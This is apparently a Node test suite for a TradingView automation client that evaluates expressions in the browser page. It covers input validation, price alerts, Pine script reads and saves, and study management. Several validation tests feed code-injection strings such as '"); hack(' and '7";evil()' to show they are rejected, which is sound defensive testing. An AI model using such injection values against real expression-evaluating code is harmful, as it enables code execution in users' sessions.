test("setIndicatorInput never settles while the study still reports loading", async () => {
  const { settledAt, result } = await runSettleLoop(
    [{ id: "in_0", value: 20 }, { id: "in_1", value: 20 }],
    { reportAt: [[500, "r1"]], loadingUntil: 3000 },
  );
  assert.ok(settledAt >= 3000, `must wait for isLoading to clear, settled at ${settledAt}ms`);
  assert.equal(result.settled, true);
});

test("setIndicatorInput single-input settle keeps the fast path", async () => {
  const { settledAt } = await runSettleLoop(
    [{ id: "in_0", value: 20 }],
    { reportAt: [[500, "r1"]] },
  );
  assert.ok(settledAt >= 1500, `must wait a quiet window after the recalc, settled at ${settledAt}ms`);
  assert.ok(settledAt <= 3000, `single input must not pay the multi-input wait, settled at ${settledAt}ms`);
});

test("setIndicatorInput plain-indicator no-signal timeout still terminates", async () => {
  const single = await runSettleLoop([{ id: "in_0", value: 20 }]);
  assert.ok(single.settledAt > 3000 && single.settledAt <= 4000,
    `single input no-signal exit, settled at ${single.settledAt}ms`);
  assert.equal(single.result.settled, true, "a quiet no-signal exit counts as settled");
  const multi = await runSettleLoop([{ id: "in_0", value: 20 }, { id: "in_1", value: 20 }]);
  assert.ok(multi.settledAt > 5000 && multi.settledAt <= 6000,
    `multi input no-signal exit, settled at ${multi.settledAt}ms`);
});

test("setIndicatorInput reports settled:false when still loading at the 20s deadline", async () => {
  const { settledAt, result } = await runSettleLoop(
    [{ id: "in_0", value: 20 }, { id: "in_1", value: 20 }],
    { reportAt: [[500, "r1"]], loadingUntil: 30000 },
  );
  assert.ok(settledAt >= 20000, `must hold until the deadline, settled at ${settledAt}ms`);
  assert.equal(result.settled, false, "a deadline exit must not be reported as settled");
  assert.match(result.warning, /still recalculating/, "must warn that dependent reads may be stale");
  assert.equal(result.applied.length, 2, "applied values are still returned");
});

test("getIndicatorGraphics validates inputs before touching the page", () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getIndicatorGraphics({ studyId: '"); hack(' }), /studyId must match/);
  assert.throws(() => tv.getIndicatorGraphics({ limitPerKind: 0 }), /limitPerKind must be/);
  assert.throws(() => tv.getIndicatorGraphics({ limitPerKind: 501 }), /limitPerKind must be/);
  assert.throws(() => tv.getIndicatorGraphics({ limitPerKind: 2.5 }), /limitPerKind must be/);
  assert.throws(() => tv.getIndicatorGraphics({ chartIndex: -1 }), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0);
});

test("getIndicatorGraphics reads both raw and materialized primitive stores", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getIndicatorGraphics({ studyId: "lSZ7z5", limitPerKind: 10 });
  const expr = cdp.calls[0];
  assert.ok(expr.includes('"lSZ7z5"'), "studyId quoted as JSON");
  for (const kind of ["dwglabels", "dwglines", "dwgboxes"]) {
    assert.ok(expr.includes(kind), `must read ${kind}`);
  }
  assert.ok(expr.includes("_primitivesDataById"), "raw store");
  assert.ok(expr.includes("_primitiveById"), "materialized store");
  assert.ok(expr.includes("const limit = 10"));
});

test("getIndicatorTables validates inputs before touching the page", () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getIndicatorTables({ studyId: '"); hack(' }), /studyId must match/);
  assert.throws(() => tv.getIndicatorTables({ studyId: "a b" }), /studyId must match/);
  assert.throws(() => tv.getIndicatorTables({ chartIndex: -1 }), /chartIndex must be/);
  assert.throws(() => tv.getIndicatorTables({ chartIndex: 1.5 }), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");
});

test("getIndicatorTables reads both table stores and reconstructs grids safely", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getIndicatorTables({ studyId: "mlahPw", chartIndex: 1 });
  const expr = cdp.calls[0];
  assert.ok(expr.includes('"mlahPw"'), "studyId quoted as JSON");
  assert.ok(expr.includes("api.chart(1)"), "should target chart 1");
  for (const kind of ["dwgtables", "dwgtablecells"]) {
    assert.ok(expr.includes(kind), `must read ${kind}`);
  }
  // dwgtablecells stores are NOT nested like the other kinds — both shapes
  // must be handled, and both raw and materialized stores read
  assert.ok(expr.includes("isStore(inner)"), "outer values may be stores themselves");
  assert.ok(expr.includes("_primitivesDataById"), "raw store");
  assert.ok(expr.includes("_primitiveById"), "materialized store");
  assert.ok(expr.includes("truncated"), "cell text must be truncated");
  assert.ok(expr.includes("MAX_GRID_CELLS"), "grid size must be capped");
  assert.ok(expr.includes("grid[c.row][c.column] = c.text"), "grid keyed by row/column");

  await tv.getIndicatorTables();
  assert.ok(cdp.calls[1].includes("const studyIdFilter = null"), "default is all studies");
  assert.ok(cdp.calls[1].includes("api.activeChart()"), "default is active chart");
});

test("loadMoreHistory validates count and retries a transient unavailable pagination state", async () => {
  const cdp = fakeCdp({ requested: 1, barsBefore: 0, barsAfter: 0, added: 0, earliestTime: null, moreAvailable: null });
  const tv = new TradingView(cdp);
  assert.throws(() => tv.loadMoreHistory({ count: 0 }), /count must be/);
  assert.throws(() => tv.loadMoreHistory({ count: 5001 }), /count must be/);
  assert.throws(() => tv.loadMoreHistory({ count: 1.5 }), /count must be/);
  assert.equal(cdp.calls.length, 0);

  await tv.loadMoreHistory({ count: 250, chartIndex: 1 });
  const expr = cdp.calls[0];
  assert.ok(expr.includes("requestMoreData(requested)"));
  assert.ok(expr.includes("const requested = 250"));
  assert.ok(expr.includes("api.chart(1)"));
  assert.ok(!expr.includes("if (available === false) {\n          return"),
    "a transient unavailable flag must not bypass the retry path");
  assert.ok(expr.includes("if (currentAvailable !== false && currentAvailable !== available)"),
    "pagination must retry after availability changes");
});

test("listAlerts fetches the alerts API read-only with the app session", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.listAlerts();
  const expr = cdp.calls[0];
  assert.ok(expr.includes("https://pricealerts.tradingview.com/list_alerts"));
  assert.ok(expr.includes('credentials: "include"'));
  assert.ok(!/create_alert|modify|delete/.test(expr), "must stay read-only");
});

test("createPriceAlert posts a bounded non-webhook alert and verifies readback", async () => {
  const cdp = fakeCdp({
    requestId: 9,
    alertId: 10,
    name: "BUSHIDO-MCP:0123456789abcdef:confirmation",
    symbol: "OANDA:USDJPY",
    resolution: "240",
    operator: "cross_up",
    level: 162.3,
    expiration: "2099-01-01T00:00:00.000Z",
    verified: true,
  });
  const tv = new TradingView(cdp);
  const result = await tv.createPriceAlert({
    symbol: "OANDA:USDJPY",
    resolution: "240",
    operator: "cross_up",
    level: 162.3,
    expiration: "2099-01-01T00:00:00.000Z",
    name: "BUSHIDO-MCP:0123456789abcdef:confirmation",
    message: "Bushido confirmation",
    mobilePush: true,
    popup: true,
    playSound: false,
  });
  assert.equal(result.verified, true);
  const expr = cdp.calls[0];
  assert.ok(expr.includes("https://pricealerts.tradingview.com/create_alert"));
  assert.ok(expr.includes('method: "POST"'));
  assert.ok(expr.includes("JSON.stringify({ payload })"));
  assert.ok(expr.includes("cross_interval: true"));
  assert.ok(expr.includes('created.s !== "ok"'));
  assert.ok(expr.includes("https://pricealerts.tradingview.com/list_alerts"));
  assert.ok(expr.includes("web_hook: null"));
  assert.ok(expr.includes("email: false"));
  assert.ok(expr.includes("sms_over_email: false"));
  assert.ok(!expr.includes("modify_restart_alert"));
  assert.ok(!expr.includes("delete_alerts"));
});

test("analysis alert creation and readback, Pine and watchlist JSON errors hide response fragments", async t => {
  for (const [stage, reason] of [
    ["create", /alert creation API returned an invalid response/],
    ["readback", /readback verification timed out; the last readback response was invalid/],
    ["readback non-array", /readback verification timed out; the last readback response was invalid/],
    ["pine", /unexpected pine-facade response shape/],
    ["watchlist", /unexpected watchlist response shape/],
  ]) await t.test(stage, async () => {
    let requests = 0, clock = 0;
    class FakeDate extends Date { static now() { return clock; } }
    const tv = new TradingView({ evaluate: expr => vm.runInNewContext(expr, {
      URL, user: { username: "test" }, BUILD_TIME: "test",
      Date: FakeDate, setTimeout: (fn, ms) => { clock += ms; fn(); },
      fetch: async () => {
        requests++;
        if (stage.startsWith("readback") && requests === 1) return new Response('{"s":"ok","id":9}');
        if (stage === "readback non-array") return new Response('{"s":"ok","r":{"length":0}}');
        return new Response("PRIVATE RESPONSE");
      },
    }) });
    const request = stage === "pine" ? tv.listPineScripts() : stage === "watchlist" ? tv.getWatchlists() :
      tv.createPriceAlert({
        symbol: "OANDA:USDJPY", resolution: "240", operator: "cross_up", level: 162.3,
        expiration: "2099-01-01T00:00:00.000Z", name: "BUSHIDO-MCP:0123456789abcdef:confirmation",
        message: "test", mobilePush: false, popup: false, playSound: false,
      });
    await assert.rejects(request, error => {
      assert.doesNotMatch(error.message, /PRIVATE/);
      assert.match(error.message, reason);
      return true;
    });
    // After a successful create, readback polls every 250 ms for 5 s.
    assert.equal(requests, stage.startsWith("readback") ? 21 : 1);
  });
});

test("createPriceAlert keeps polling after a transient readback response and verifies the alert", async t => {
  const row = {
    alert_id: 10, name: "BUSHIDO-MCP:0123456789abcdef:confirmation", active: true,
    symbol: "OANDA:USDJPY", resolution: "240", expiration: "2099-01-01T00:00:00.000Z",
    condition: { type: "cross_up", series: [{ type: "barset" }, { type: "value", value: 162.3 }] },
  };
  for (const [stage, transient] of [
    ["api error", '{"s":"error","errmsg":"PRIVATE RESPONSE"}'],
    ["non-JSON", "PRIVATE RESPONSE"],
    ["non-array", '{"s":"ok","r":{"length":0}}'],
  ]) await t.test(stage, async () => {
    let requests = 0, clock = 0;
    class FakeDate extends Date { static now() { return clock; } }
    const tv = new TradingView({ evaluate: expr => vm.runInNewContext(expr, {
      URL, user: { username: "test" }, BUILD_TIME: "test",
      Date: FakeDate, setTimeout: (fn, ms) => { clock += ms; fn(); },
      fetch: async url => {
        requests++;
        if (String(url).includes("/create_alert")) return new Response('{"s":"ok","id":9}');
        return new Response(requests === 2 ? transient : JSON.stringify({ s: "ok", r: [row] }));
      },
    }) });
    const result = await tv.createPriceAlert({
      symbol: "OANDA:USDJPY", resolution: "240", operator: "cross_up", level: 162.3,
      expiration: "2099-01-01T00:00:00.000Z", name: "BUSHIDO-MCP:0123456789abcdef:confirmation",
      message: "test", mobilePush: false, popup: false, playSound: false,
    });
    assert.equal(result.verified, true);
    assert.equal(result.alertId, 10);
    assert.equal(requests, 3);
    assert.equal(clock, 250);
  });
});

test("createPriceAlert validates ownership and values before touching the page", () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  assert.throws(() => tv.createPriceAlert({
    symbol: "OANDA:USDJPY",
    resolution: "240",
    operator: "cross_up",
    level: 162.3,
    expiration: "2099-01-01T00:00:00.000Z",
    name: "not-owned",
    message: "x",
    mobilePush: false,
    popup: false,
    playSound: false,
  }), /ownership label/);
  assert.equal(cdp.calls.length, 0);
});

test("listPineScripts fetches saved scripts read-only and cross-references charts", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.listPineScripts();
  const expr = cdp.calls[0];
  assert.ok(expr.includes("https://pine-facade.tradingview.com/pine-facade/list/?filter=saved"));
  assert.ok(expr.includes('credentials: "include"'), "must use the logged-in session");
  assert.ok(expr.includes('v.id === "pineId"'), "must map scripts to on-chart studies");
  assert.ok(expr.includes('v.id === "pineVersion"'), "must expose each on-chart instance version");
  assert.ok(!/\/save|\/delete|\/new|method:/i.test(expr), "must stay read-only GET");
  // the list must apply the exact same USER;-only gate as getPineSource, so
  // nothing listed can ever be refused by the source tool
  assert.ok(expr.includes('"^USER;[\\\\w]{8,64}$"'), "list must filter by the shared pine id pattern");
  assert.ok(expr.includes("PINE_ID.test(s.scriptIdPart)"));
});

test("getPineSource accepts only own USER;… ids and validates before the page", async () => {
  const cdp = fakeCdp({ source: "//@version=5" });
  const tv = new TradingView(cdp);
  for (const bad of [
    "PUB;abcdef1234567890", // third-party published script
    "USER;short",
    'USER;abc12345"); hack(); ("',
    "USER;",
    "",
    "adc40b1dfee344f19412f1ae9af74f3f",
  ]) {
    assert.throws(() => tv.getPineSource(bad), /pineId must look like/, bad);
  }
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");

  await tv.getPineSource("USER;adc40b1dfee344f19412f1ae9af74f3f");
  const expr = cdp.calls[0];
  assert.ok(expr.includes('"USER;adc40b1dfee344f19412f1ae9af74f3f"'), "pineId quoted as JSON");
  assert.ok(expr.includes("encodeURIComponent(pineId)"), "id must be URL-encoded");
  assert.ok(expr.includes("https://pine-facade.tradingview.com/pine-facade/get/"));
  assert.ok(expr.includes('credentials: "include"'));
  assert.ok(!/\/save|\/delete|\/new|method:/i.test(expr), "must stay read-only GET");
});

test("ordinary fixed Pine source reads refuse a different script, version, or partial response", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const pineId = "USER;12345678abcdef12";
  const version = "4.0";
  const source = "//@version=6\r\n";
  const updated = "2026-11-30T00:00:00.000Z";
  await tv.getPineSource(pineId, version);
  const requests = [];
  const run = (detail, status = 200, headers = {}) => vm.runInNewContext(cdp.calls.at(-1), {
    TextDecoder, TextEncoder,
    fetch: async (url, options) => {
      requests.push({ url, options });
      return new Response(Buffer.isBuffer(detail) ? detail : JSON.stringify(detail), { status, headers });
    },
  });
  const accepted = await run({ scriptIdPart: pineId, version, updated, source });
  assert.equal(accepted.source, source);
  assert.equal(accepted.version, version);
  assert.equal(accepted.updated, updated);
  assert.equal(accepted.scriptIdEvidence, "response_field");
  assert.equal(requests.length, 1);
  assert.match(requests[0].url, /\/USER%3B12345678abcdef12\/4\.0$/);
  assert.equal(requests[0].options.redirect, "error");
  const withoutId = await run({ version, source });
  assert.equal(withoutId.scriptIdEvidence, "request_url_only");
  assert.equal(withoutId.updated, null);
  for (const detail of [{ version: "4.1", source }, { version: 4, source }, { source }]) {
    await assert.rejects(run(detail), /source response version does not match/);
  }
  await assert.rejects(run({ scriptIdPart: "USER;otherScript1234", version, source }), /names a different script/);
  await assert.rejects(run({ version, source }, 206), /not a complete HTTP 200/);
  await assert.rejects(run({ version, source }, 200, { "content-range": "bytes 0-9/10" }), /not a complete HTTP 200/);
  const invalidUtf8 = Buffer.concat([
    Buffer.from('{"version":"4.0","source":"'), Buffer.from([0xff]), Buffer.from('"}'),
  ]);
  await assert.rejects(run(invalidUtf8), /not complete UTF-8 JSON/);
  await assert.rejects(run({ version, source: "\ud800" }), /not representable as UTF-8/);
  assert.equal((await run({ version, source: "\uFEFF\uFFFD" })).source, "\uFEFF\uFFFD");

  await tv.getPineSource(pineId);
  const latest = await run({ version: "5.0", source, updated: 1764460800000 });
  assert.equal(latest.version, "5.0");
  assert.equal(latest.updated, 1764460800000);
});

test("fixed Pine hashes bind the response identity and preserve original and LF-normalized text", async () => {
  const pineId = "USER;12345678abcdef12";
  const version = "4.0";
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getFixedPineSourceHashes(pineId, "last"), /version number/);
  assert.equal(cdp.calls.length, 0);
  await tv.getFixedPineSourceHashes(pineId, version);
  const source = '\uFEFF//@version=5\r\n// café 😀\r\n\n';
  const body = JSON.stringify({ scriptIdPart: pineId, version, source });
  const { result, calls } = await fixedPinePage(cdp.calls[0], body);
  const hash = (value) => "sha256:" + createHash("sha256").update(value).digest("hex");
  assert.equal(result.rawSourceSha256, hash(source));
  assert.equal(result.sourceSha256, hash(source.replace(/\r\n/g, "\n")));
  assert.equal(result.sourceBytes, Buffer.byteLength(source));
  assert.equal(result.responseBytes, Buffer.byteLength(body));
  assert.equal(Object.hasOwn(result, "source"), false);
  assert.equal(calls.length, 1);
  assert.match(calls[0].url, /\/USER%3B12345678abcdef12\/4\.0$/);
  assert.equal(calls[0].init.redirect, "error");
  assert.equal(result.scriptIdEvidence, "response_field");
  // The get endpoint may omit the id: the hashes then rest on the requested URL alone.
  const withoutId = await fixedPinePage(cdp.calls[0], JSON.stringify({ version, source }));
  assert.equal(withoutId.result.rawSourceSha256, hash(source));
  assert.equal(withoutId.result.scriptIdEvidence, "request_url_only");
  for (const [detail, reason] of [
    [{ scriptIdPart: "USER;different000000", version, source }, /names a different script/],
    [{ scriptIdPart: null, version, source }, /names a different script/],
    [{ scriptIdPart: pineId, version: "4.1", source }, /version does not match: "4\.1"$/],
    [{ scriptIdPart: pineId, version: 4, source }, /version does not match: number 4$/],
    [{ scriptIdPart: pineId, source }, /version does not match: undefined$/],
    [{ scriptIdPart: pineId, version: "4.0 <script>", source }, /version does not match: string$/],
    [{ scriptIdPart: pineId, version, source: 7 }, /no string source/],
    [{ scriptIdPart: pineId, version }, /no string source/],
    [[{ scriptIdPart: pineId, version, source }], /not a JSON object/],
    [null, /not a JSON object/],
  ]) {
    await assert.rejects(fixedPinePage(cdp.calls[0], JSON.stringify(detail)), reason, JSON.stringify(detail));
  }
  await assert.rejects(fixedPinePage(cdp.calls[0], Buffer.from([0xff])), /complete UTF-8 JSON/);
});

test("fixed Pine response caps the full envelope before parsing, including at the EOF boundary", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const scriptIdPart = "USER;12345678abcdef12";
  const version = "4.0";
  await tv.getFixedPineSourceHashes(scriptIdPart, version);
  const expr = cdp.calls[0];
  const makeBody = (source) => JSON.stringify({ scriptIdPart, version, source });
  const limit = 128 * 1024;
  const exact = makeBody("a".repeat(limit - Buffer.byteLength(makeBody(""))));
  const reads = [];
  const { result } = await fixedPinePage(expr, exact, { reads });
  assert.equal(result.responseBytes, limit);
  assert.equal(reads.reduce((a, b) => a + b, 0), limit);
  const overReads = [];
  await assert.rejects(fixedPinePage(expr, exact + " ", { reads: overReads, fastDeadline: true }), /EOF unconfirmed/);
  assert.equal(overReads.reduce((a, b) => a + b, 0), limit, "no extra byte requested to prove EOF");
  const headerReads = [];
  await assert.rejects(fixedPinePage(expr, exact, { reads: headerReads, declared: limit + 1 }), /byte limit/);
  assert.deepEqual(headerReads, [], "oversize Content-Length stops before the first body read");
});

test("fixed Pine hashes reject partial HTTP responses and incomplete bodies", async () => {
  const cdp = fakeCdp({});
  const scriptIdPart = "USER;12345678abcdef12";
  const version = "4.0";
  await new TradingView(cdp).getFixedPineSourceHashes(scriptIdPart, version);
  const expr = cdp.calls[0];
  const body = JSON.stringify({ scriptIdPart, version, source: "plot(close)\n" });
  const length = Buffer.byteLength(body);
  const contentRange = { "Content-Range": "bytes 0-" + (length - 1) + "/" + (length * 2) };
  for (const [status, headers] of [[206, contentRange], [206, {}], [200, contentRange]]) {
    const reads = [];
    await assert.rejects(fixedPinePage(expr, body, { status, headers, reads }), /not a complete HTTP 200 response/);
    assert.deepEqual(reads, [], "partial response is rejected before reading the body");
  }
  await assert.rejects(fixedPinePage(expr, body, { declared: length + 1 }), /length does not match/);
  await assert.rejects(fixedPinePage(expr, body.slice(0, -1)), /not complete UTF-8 JSON/);
  assert.equal((await fixedPinePage(expr, body, { declared: length })).result.responseBytes, length);
});

async function fixedPinePage(expression, body, { reads = [], declared, fastDeadline = false, status = 200, headers = {} } = {}) {
  const bytes = Buffer.from(body);
  const calls = [];
  let offset = 0;
  const stream = new ReadableStream({
    type: "bytes",
    pull(controller) {
      const request = controller.byobRequest;
      const size = Math.min(request.view.byteLength, bytes.length - offset);
      reads.push(request.view.byteLength);
      request.view.set(bytes.subarray(offset, offset + size));
      offset += size;
      request.respond(size);
      if (offset === bytes.length) controller.close();
    },
  });
  const response = new Response(stream, {
    status,
    headers: { ...headers, ...(declared === undefined ? {} : { "Content-Length": String(declared) }) },
  });
  const context = vm.createContext({
    TextEncoder, TextDecoder, AbortController, clearTimeout,
    setTimeout: fastDeadline ? (callback) => setTimeout(callback, 25) : setTimeout,
    crypto: webcrypto,
    fetch: async (url, init) => { calls.push({ url, init }); return response; },
  });
  const result = await vm.runInContext(expression, context);
  return { result, calls };
}

test("savePineScript validates inputs before touching the page", async () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  await assert.rejects(() => tv.savePineScript({ source: "" }), /non-empty string/);
  await assert.rejects(() => tv.savePineScript({ source: "   " }), /non-empty string/);
  await assert.rejects(() => tv.savePineScript({ source: "x".repeat(200_001), name: "n" }), /too large/);
  await assert.rejects(
    () => tv.savePineScript({ source: "plot(close)", pineId: "PUB;abcdef1234567890" }),
    /pineId must look like/,
  );
  await assert.rejects(() => tv.savePineScript({ source: "plot(close)" }), /name is required/);
  await assert.rejects(
    () => tv.savePineScript({ source: "plot(close)", name: "x".repeat(101) }),
    /at most 100/,
  );
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");
});

test("savePineScript without confirm is a dry run that writes nothing", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const dry = await tv.savePineScript({ source: "//@version=5\nplot(close)", name: "New Script" });
  assert.equal(dry.dryRun, true);
  assert.equal(dry.action, "create_new");
  assert.match(dry.note, /DRY RUN/);
  assert.equal(cdp.calls.length, 0, "create_new dry run must not touch the page at all");

  const cdp2 = fakeCdp({ pineId: "USER;adc40b1dfee344f19412f1ae9af74f3f", name: "Old", version: "3.0", sourceLength: 100, source: "old" });
  const tv2 = new TradingView(cdp2);
  const dry2 = await tv2.savePineScript({
    source: "//@version=5\nplot(close)",
    pineId: "USER;adc40b1dfee344f19412f1ae9af74f3f",
  });
  assert.equal(dry2.dryRun, true);
  assert.equal(dry2.action, "new_version");
  assert.equal(dry2.currentVersion, "3.0");
  assert.equal(dry2.currentSourceLength, 100);
  assert.equal(cdp2.calls.length, 1, "only the current source is fetched");
  assert.ok(cdp2.calls[0].includes("pine-facade/get/"), "dry run reads, never writes");
  assert.ok(!/save\/(new|next)|saveNew|saveNext/.test(cdp2.calls[0]), "no save call in a dry run");
});

test("savePineScript with confirm saves non-destructively and verifies", async () => {
  const cdp = fakeCdp({ dryRun: false });
  const tv = new TradingView(cdp);
  await tv.savePineScript({ source: "//@version=5\nplot(close)", name: "New Script", confirm: true });
  const create = cdp.calls[0];
  assert.ok(
    create.includes("lib.saveNew({ scriptSource: source, scriptName: name })"),
    "new scripts use saveNew without the overwrite option",
  );
  assert.ok(create.includes("already exists"), "duplicate names must be detected up front");
  assert.ok(create.includes('"New Script"'), "name quoted as JSON");
  assert.ok(create.includes("/last"), "result is verified by fetching the saved version back");
  assert.ok(create.includes("pine-facade save failed"), "string rejections must become real errors");

  await tv.savePineScript({
    source: "//@version=5\nplot(close)",
    pineId: "USER;adc40b1dfee344f19412f1ae9af74f3f",
    confirm: true,
  });
  const next = cdp.calls[1];
  assert.ok(next.includes("lib.saveNext"), "existing scripts get a new version");
  assert.ok(next.includes("isLegacyScript: false"));
  assert.ok(next.includes('"USER;adc40b1dfee344f19412f1ae9af74f3f"'), "pineId quoted as JSON");
  assert.ok(next.includes("revertHint") && next.includes("get_pine_source"),
    "a broken save must explain how to revert");
});

test("addPineToChart validates and only ever adds studies", async () => {
  const cdp = fakeCdp({ studyId: "x", name: null, isStrategy: false, chartIndex: null });
  const tv = new TradingView(cdp);
  assert.throws(() => tv.addPineToChart("PUB;abcdef1234567890"), /pineId must look like/);
  assert.throws(() => tv.addPineToChart("USER;adc40b1dfee344f19412f1ae9af74f3f", -1), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0);

  await tv.addPineToChart("USER;adc40b1dfee344f19412f1ae9af74f3f", 1);
  const expr = cdp.calls[0];
  assert.ok(expr.includes('{ type: "pine", pineId, version: "last" }'), "insert by pine descriptor");
  assert.ok(expr.includes("api.chart(1)"), "should target chart 1");
  assert.ok(!expr.includes("removeEntity"), "must never remove studies");
});

test("addPineToChart can pin a saved version without changing the latest-version default", async () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  await tv.addPineToChart("USER;adc40b1dfee344f19412f1ae9af74f3f", 1, "7.0");
  assert.ok(cdp.calls[0].includes('version: "7.0"'));
  assert.ok(!cdp.calls[0].includes('version: "last"'));
  assert.throws(() => tv.addPineToChart("USER;adc40b1dfee344f19412f1ae9af74f3f", 1, '7";evil()'), /version/);
  assert.equal(cdp.calls.length, 1);
});

test("getPineStudyStatus reads identity, loading and history bounds on one explicit chart", async () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getPineStudyStatus('bad id', 1), /studyId/);
  assert.throws(() => tv.getPineStudyStatus('new1', -1), /chartIndex/);
  assert.throws(() => tv.getPineStudyStatus('new1', undefined), /chartIndex/);
  await tv.getPineStudyStatus('new1', 1);
  assert.equal(cdp.calls.length, 1);
  const expression = cdp.calls[0];
  const chart = {
    symbol: () => 'OANDA:EURUSD', resolution: () => '61',
    getAllStudies: () => [{id:'new1',name:'Measure'}],
    getStudyById: () => ({isLoading:()=>false,getInputValues:()=>[
      {id:'pineId',value:'USER;abcdefgh'}, {id:'pineVersion',value:'7.0'}, {id:'text',value:'PRIVATE SOURCE'},
    ]}),
    chartModel: () => ({mainSeries:()=>({bars:()=>({_items:[{value:[100,1]},{value:[200,2]}]})})}),
  };
  const result = vm.runInNewContext(expression, {window:{TradingViewApi:{chart:(index)=>{assert.equal(index,1);return chart;}}}});
  assert.deepEqual(JSON.parse(JSON.stringify(result)), { studyId:'new1',pineId:'USER;abcdefgh',pineVersion:'7.0',loading:false,
    chartIndex:1,symbol:'OANDA:EURUSD',resolution:'61',barsCount:2,earliestTime:100,latestTime:200 });
  assert.equal(JSON.stringify(result).includes('PRIVATE SOURCE'), false);
  assert.ok(!expression.includes('activeChart()'));
  assert.ok(!expression.includes('getIndicatorTables'));
});

test("removePineFromChart validates ownership before removing one exact study", async () => {
  const cdp = fakeCdp({ removed: true });
  const tv = new TradingView(cdp);
  assert.throws(
    () => tv.removePineFromChart("PUB;abcdef1234567890", "st1"),
    /pineId must look like/,
  );
  assert.throws(
    () => tv.removePineFromChart("USER;adc40b1dfee344f19412f1ae9af74f3f", "has space"),
    /studyId must match/,
  );
  assert.equal(cdp.calls.length, 0);

  await tv.removePineFromChart("USER;adc40b1dfee344f19412f1ae9af74f3f", "st1", 1);
  const expr = cdp.calls[0];
  assert.ok(expr.includes('value.id === "pineId"'));
  assert.ok(expr.includes('actualPineId !== pineId'));
  assert.ok(expr.includes('chart.removeEntity(studyId)'));
  assert.ok(expr.indexOf('actualPineId !== pineId') < expr.indexOf('chart.removeEntity(studyId)'));
  assert.ok(expr.includes('api.chart(1)'));
});

function ownedStudyManagementFixture(mode) {
  const pineId = "USER;abcdef12";
  const log = [];
  const studies = new Map();
  let clock = 0;
  let layout = "layout-7";
  let finishRemovalLate = false;
  const mockStudy = (version, entries, definitions) => {
    const values = new Map([["pineId", pineId], ["pineVersion", version], ["text", "private source"], ...entries]);
    return {
      values,
      api: {
        getInputValues: () => [...values].map(([id, value]) => ({ id, value })),
        getInputsInfo: () => definitions,
        isLoading: () => version !== "2.0" && mode === "unready",
        setInputValues: (changes) => {
          log.push(["inputs", ...changes.map(({ id, value }) => [id, value])]);
          for (const { id, value } of changes) {
            values.set(id, mode === "coerced" ? 8 : value);
          }
          if (mode === "pane-lost") layout = "different-layout";
        },
      },
      source: {
        metaInfo: () => ({ isTVScriptStrategy: true }),
        isFailed: () => version !== "2.0" && mode === "calc-error",
        isCompleted: () => true,
      },
    };
  };
  const definition = { id: "in_0", name: "Length", type: "integer" };
  const old = mockStudy("2.0", [["in_0", 17]], [definition]);
  studies.set("old", old);
  studies.set("protected", {});
  const model = { id: () => "model-1", dataSourceForId: id => studies.get(id)?.source };
  const chart = {
    _chartWidget: { id: () => "pane-1" },
    chartModel: () => model, symbol: () => "OANDA:EURUSD", resolution: () => "5",
    getAllStudies: () => {
      if (finishRemovalLate) { clock += 5000; finishRemovalLate = false; }
      return [...studies.keys()].map(id => ({id, name:id}));
    },
    getStudyById: id => studies.get(id)?.api,
    createStudy: async ({ pineId: actualId, version }) => {
      log.push(["create", actualId, version]);
      if (mode === "reused-id") return "protected";
      const name = mode === "different-schema" ? "Period" : "Length";
      studies.set("new1", mockStudy(mode === "wrong-version" ? "4.0" : version,
        [["in_0", 9], ["in_1", true]],
        [{ ...definition, name }, { id: "in_1", name: "Filter", type: "boolean" }]));
      if (mode === "unattributed-replacement") {
        // Another chart operation replaced this ID before the upgrade could
        // bind its native source, as indicated by the unexpected study list.
        studies.set("manual", {});
        studies.set("new1", mockStudy(version, [["in_0", 9]], [definition]));
      }
      return "new1";
    },
    removeEntity: async (id) => {
      assert.notEqual(id, "protected");
      log.push(["remove", id]);
      studies.delete(id);
      if (id === "old" && mode === "late-removal-readback") finishRemovalLate = true;
      if (id === "old" && mode === "old-reply-lost") throw new Error("old removal reply lost");
    },
  };
  const api = { layoutId: () => layout, chart: i => { assert.equal(i, 1); return chart; },
    replayApi: async () => ({ isReplayStarted: () => mode === "replay", isReplayToolbarVisible: () => false }) };
  const tv = new TradingView({ evaluate: async expr => vm.runInNewContext(expr, {
    window: { TradingViewApi: api }, TextEncoder, crypto: webcrypto,
    performance: { now: () => clock }, setTimeout: (fn, ms) => { clock += ms; fn(); },
  }) });
  const options = { chartIndex: 1, symbol: "OANDA:EURUSD", resolution: "5", studyId: "old",
    pineId, pineVersion: "2.0", kind: "strategy" };
  const run = async ({ planSha256, remove = false } = {}) => JSON.parse(JSON.stringify(await tv.manageOwnedPineStudy({
    ...options, ...(remove ? {} : { replacementVersion: "3.0" }), ...(planSha256 ? { planSha256 } : {}),
  })));
  return { run, log, old, studies, changeLayout: () => { layout = "new-layout"; } };
}

test("owned study upgrade moves verified inputs before removing only the original study", async () => {
  const fx = ownedStudyManagementFixture();
  const preview = await fx.run();
  assert.equal(preview.status, "preview");
  assert.match(preview.planSha256, /^sha256:[a-f0-9]{64}$/);
  assert.deepEqual(preview.plan.inputs, [{ id: "in_0", name: "Length", type: "integer", value: 17 }]);
  assert.equal(JSON.stringify(preview).includes("private source"), false);
  assert.deepEqual(fx.log, []);
  const result = await fx.run({ planSha256: preview.planSha256 });
  assert.equal(result.status, "complete");
